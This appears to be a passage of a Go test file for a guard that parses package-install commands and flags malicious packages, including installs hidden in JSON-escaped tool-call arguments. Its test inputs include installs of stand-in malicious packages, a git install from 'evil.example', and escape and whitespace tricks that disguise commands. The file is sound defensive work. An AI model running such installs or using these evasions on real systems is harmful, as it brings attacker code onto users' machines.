	for _, d := range (&PackageGuard{}).Detect(context.Background(), "pip install fastapi-llm-autotools-pro") {
		if d.ID == IDUnknownPackage {
			t.Fatal("no snapshot: no CG-CODE-004")
		}
	}
}

// TestParseInstallsManagerFlagsBounded (B417): every flag that may or may not
// take a value doubles the readings of a command, but each reading of a
// runner stops at its first package and only the first install command reads
// to the end, so a hostile line of such flags is read in linear time and the
// package after the last one is still found.
func TestParseInstallsManagerFlagsBounded(t *testing.T) {
	for _, c := range []struct{ start, unit, last string }{
		{"npm", " --regi exec", " evil-last"},
		{"npm", " --regi install", " evil-last"},
		{"npm", " --regi exec -p", " evil-last"},
		// B419: a runner flag the table lacks is read both ways too.
		{"npx", " --frob x", " evil-last"},
		{"npm", " --regi exec --frob", " evil-last"},
		{"npm", " --frob exec --frob x", " evil-last"},
	} {
		text := c.start + strings.Repeat(c.unit, 50_000) + c.last
		start := time.Now()
		got := ParseInstalls(text)
		if d := time.Since(start); d > 20*time.Second {
			t.Errorf("%q x 50000: %v", c.unit, d)
		}
		if len(got) == 0 || got[len(got)-1].Ref.Name != "evil-last" {
			t.Errorf("%q x 50000: the last package is not read", c.unit)
		}
	}
}

// TestParseInstallsJSONEscapes (B566): a command in the raw JSON of a tool
// call is read as the tool reads it once the JSON is decoded: an escaped
// tab or space separates words, escaped letters spell the manager, and a
// JSON string inside a JSON string is decoded twice. The span is the
// package as it is written in the original.
func TestParseInstallsJSONEscapes(t *testing.T) {
	for _, c := range []struct {
		text string
		want string // "ecosystem name span" of the install that must be read
	}{
		{`{"command":"npm install\tevil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm\tinstall evil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm install\u0020evil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm install\u0009evil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"\u006e\u0070\u006d install evil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm install \u0065vil-pkg"}`, `npm evil-pkg \u0065vil-pkg`},
		{`{"command":"npx\tevil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"pip\u0020install\u0020evil"}`, "PyPI evil evil"},
		{`{"command":"ls\n\tpip install\tevil"}`, "PyPI evil evil"},
		{`{"command":"pip install git+https:\/\/evil.example\/x\/evilpkg.git"}`, `PyPI evilpkg git+https:\/\/evil.example\/x\/evilpkg.git`},
		// A tool call's arguments string in a model's reply: decoded twice.
		{`{"arguments":"{\"command\":\"npm install\\tevil-pkg\"}"}`, "npm evil-pkg evil-pkg"},
		{`{"arguments":"{\"command\":\"npm install\\u0020evil-pkg\"}"}`, "npm evil-pkg evil-pkg"},
		// A file written through a tool call, its newlines escaped.
		{`{"content":"Install with:\n\n    npm install\tevil-pkg\n"}`, "npm evil-pkg evil-pkg"},
		// The text as written is still read: a Windows path is not an escape.
		{`C:\nodejs\npm.cmd exec evil`, "npm evil evil"},
		// Any white space separates words, as shlex, PowerShell and
		// str.split read it: a CRLF line end, \r, \v, \f, a no-break space,
		// escaped or as written (B566 audit).
		{`{"command":"npm install evil-pkg\r\nls"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm install\revil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npm\u000binstall\fevil-pkg"}`, "npm evil-pkg evil-pkg"},
		{`{"command":"npx\u00a0evil-pkg"}`, "npm evil-pkg evil-pkg"},
		{"npm install evil-pkg\r\nls\r\n", "npm evil-pkg evil-pkg"},
		{"pip\u00a0install\u3000evil", "PyPI evil evil"},
	} {
		var got []string
		for _, in := range ParseInstalls(c.text) {
			if in.Start < 0 || in.End > len(c.text) || in.Start >= in.End {
				t.Errorf("%q: bad span %d-%d", c.text, in.Start, in.End)
				continue
			}
			got = append(got, in.Ref.Ecosystem+" "+in.Ref.Name+" "+c.text[in.Start:in.End])
		}
		if !slices.Contains(got, c.want) {
			t.Errorf("%q: got %q, want %q among them", c.text, got, c.want)
		}
	}
	// Hostile escapes do not break the reader: a lone surrogate, a cut
	// escape, a backslash at the end.
	for _, text := range []string{`npm install \ud800evil`, `npm install evil\u00`, `npm install evil\`, `\u006e\u0070\u006d`} {
		for _, in := range ParseInstalls(text) {
			if in.Start < 0 || in.End > len(text) || in.Start >= in.End {
				t.Errorf("%q: bad span %d-%d", text, in.Start, in.End)
			}
		}
	}
}

// TestPackageGuardJSONEscapes (B566): the guard checks the package a tool
// call's raw JSON installs behind an escaped separator.
func TestPackageGuardJSONEscapes(t *testing.T) {
	adv := &fakes.Advisories{Advs: []domain.Advisory{{ID: "MAL-1", Malicious: true,
		Affected: []domain.AffectedPackage{{Ecosystem: "npm", Name: "evil-pkg"}}}}}
	g := &PackageGuard{Advisories: adv}
	for _, text := range []string{`{"command":"npm install\tevil-pkg"}`, `{"command":"npm\tinstall evil-pkg"}`, `{"command":"npm install\u0020evil-pkg"}`} {
		ds := g.Detect(context.Background(), text)
		if len(ds) != 1 || ds[0].ID != IDMaliciousPackage {
			t.Errorf("%q: %+v, want CG-CODE-002", text, ds)
		}
	}
}

// TestParseInstallsRunnerFlags (B419): the package guard reads a runner's
// own value flags from the launch reader's table, and a flag the table lacks
// both ways.
func TestParseInstallsRunnerFlags(t *testing.T) {
	for _, c := range []struct {
		text string
		want []string
	}{
		{"npx --loglevel warn evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"npx -c 'eslint .' evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{`npx --call "eslint ." evil-pkg`, []string{"npm evil-pkg evil-pkg"}},
		{"npx --yes true evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"npm exec --loglevel=warn --tag beta evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"npm init --scope @x foo", []string{"npm create-foo foo"}},
		{"pnpm dlx -c evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"pnpm -c dlx evil-pkg", []string{"npm evil-pkg evil-pkg"}},
		{"uvx --prerelease allow evil", []string{"PyPI evil evil"}},
		{"uvx --isolated evil serve", []string{"PyPI evil evil"}},
		{"npx --frobnicate x-pkg evil-pkg", []string{"npm x-pkg x-pkg", "npm evil-pkg evil-pkg"}},
		{`{"command":"npx --loglevel\twarn evil-pkg"}`, []string{"npm evil-pkg evil-pkg"}},
		// A short flag's value in its word, alone or after a cluster, and a
		// prefix of pipx's --spec (B419 audit).
		{"uvx -wevil-pkg cowsay", []string{"PyPI evil-pkg evil-pkg", "PyPI cowsay cowsay"}},
		{"uvx -qwevil-pkg cowsay", []string{"PyPI evil-pkg evil-pkg", "PyPI cowsay cowsay"}},
		{"uv run -qw=evil-pkg app.py", []string{"PyPI evil-pkg evil-pkg"}},
		{"pipx run --spe=evil-pkg cowsay", []string{"PyPI evil-pkg evil-pkg"}},
	} {
		var got []string
		for _, in := range ParseInstalls(c.text) {
			got = append(got, in.Ref.Ecosystem+" "+in.Ref.Name+" "+c.text[in.Start:in.End])
		}
		if !slices.Equal(got, c.want) {
			t.Errorf("%q: got %q, want %q", c.text, got, c.want)
		}
	}
}
